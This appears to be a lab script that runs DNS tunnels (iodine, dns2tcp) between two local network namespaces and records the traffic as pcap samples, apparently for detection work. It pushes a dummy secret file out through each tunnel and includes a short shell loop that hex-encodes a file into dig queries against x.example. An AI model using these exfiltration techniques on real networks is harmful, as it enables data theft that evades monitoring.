#!/usr/bin/env bash
# Runs real DNS tunnels between two network namespaces of this computer and records them.
# Nothing leaves the machine. Needs root, iodine, dns2tcp and tcpdump.
#   sudo scripts/record_tunnels.sh OUTPUT_FOLDER
set -uo pipefail
out=${1:?output folder}; mkdir -p "$out"; work=$(mktemp -d)
server="ip netns exec bur-server" client="ip netns exec bur-client"
cleanup() { pkill dnsmasq; pkill iodine; pkill iodined; pkill dns2tcpd; pkill dns2tcpc; ip netns pids bur-server 2>/dev/null | xargs -r kill 2>/dev/null; ip netns pids bur-client 2>/dev/null | xargs -r kill 2>/dev/null; ip netns del bur-server; ip netns del bur-client; rm -rf "$work"; } 2>/dev/null
trap cleanup EXIT
ip netns add bur-server; ip netns add bur-client
ip link add bur0 type veth peer name bur1
ip link set bur0 netns bur-server; ip link set bur1 netns bur-client
$server ip addr add 10.53.0.1/24 dev bur0; $server ip link set bur0 up; $server ip link set lo up
$client ip addr add 10.53.0.2/24 dev bur1; $client ip link set bur1 up; $client ip link set lo up
head -c 60000 /dev/urandom > "$work/secret"

record() { $client tcpdump -q -U -i bur1 -w "$out/$1.pcap" port 53 2>/dev/null & dump=$!; sleep 1; }
stop() { sleep 1; kill $dump; wait $dump 2>/dev/null; }

for type in ${IODINE_TYPES:-NULL TXT CNAME MX SRV A}; do
  $server iodined -f -c -P test 10.99.0.1/24 t.tunnel.example >/dev/null 2>&1 & sleep 1
  record "iodine-$type"
  $client iodine -f -r -T $type -P test 10.53.0.1 t.tunnel.example >/dev/null 2>&1 &
  for _ in $(seq 40); do $client ping -c1 -W1 10.99.0.1 >/dev/null 2>&1 && break; sleep 0.5; done
  # a login session's worth of small packets, then a file going out
  $client ping -c 20 -i 0.05 10.99.0.1 >/dev/null 2>&1
  $server timeout 12 nc -l -p 9000 > "$work/got" 2>/dev/null & sleep 0.3
  $client timeout 10 nc -N 10.99.0.1 9000 < "$work/secret" 2>/dev/null
  echo "iodine $type: $(stat -c %s "$work/got") of 60000 bytes went through"
  stop; pkill iodine; pkill iodined; sleep 1
done

# An open tunnel that carries nothing, recorded only after it was set up: signs of life.
$server iodined -f -c -P test 10.99.0.1/24 t.tunnel.example >/dev/null 2>&1 & sleep 1
$client iodine -f -r -T TXT -P test 10.53.0.1 t.tunnel.example >/dev/null 2>&1 &
for _ in $(seq 60); do $client ping -c1 -W1 10.99.0.1 >/dev/null 2>&1 && break; sleep 0.5; done
sleep 3; record iodine-idle; sleep 150; stop
# The same tunnel with data coming in instead of going out.
record iodine-download
$client timeout 25 nc -l -p 9001 > "$work/got" 2>/dev/null & sleep 0.3
address=$($client ip -4 -o addr show dns0 | grep -oE '10\.99\.0\.[0-9]+' | head -1)
$server timeout 20 nc -N "$address" 9001 < "$work/secret" 2>/dev/null
echo "iodine download: $(stat -c %s "$work/got") of 60000 bytes went through"
stop; pkill iodine; pkill iodined; sleep 1

# No tool at all: a few lines of shell that put a file into names, slowly.
$server dnsmasq -k -C /dev/null --no-resolv --no-hosts --listen-address=10.53.0.1 --bind-interfaces --address=/x.example/192.0.2.1 >/dev/null 2>&1 & sleep 1
record shell-exfil
n=0; head -c 3000 "$work/secret" | od -An -v -tx1 -w20 | tr -d ' ' | while read -r piece; do
  n=$((n + 1)); $client dig +short +tries=1 +time=1 @10.53.0.1 "$n.$piece.x.example" >/dev/null; sleep 0.1
done
stop; pkill dnsmasq; sleep 1

mkdir -p "$work/jail"
printf 'listen = 10.53.0.1\nport = 53\nuser = nobody\nchroot = %s\ndomain = d.tunnel.example\nresources = copy:127.0.0.1:9100\n' "$work/jail" > "$work/d2t"
for type in ${DNS2TCP_TYPES:-TXT KEY}; do
  $server dns2tcpd -F -f "$work/d2t" >/dev/null 2>&1 & 
  $server timeout 20 nc -l 127.0.0.1 9100 > "$work/got" 2>/dev/null & sleep 1
  record "dns2tcp-$type"
  $client dns2tcpc -r copy -z d.tunnel.example -T $type -l 9200 10.53.0.1 >/dev/null 2>&1 & sleep 2
  $client timeout 15 nc -N 127.0.0.1 9200 < "$work/secret" 2>/dev/null
  echo "dns2tcp $type: $(stat -c %s "$work/got") of 60000 bytes went through"
  stop; pkill dns2tcpc; pkill dns2tcpd; sleep 1
done
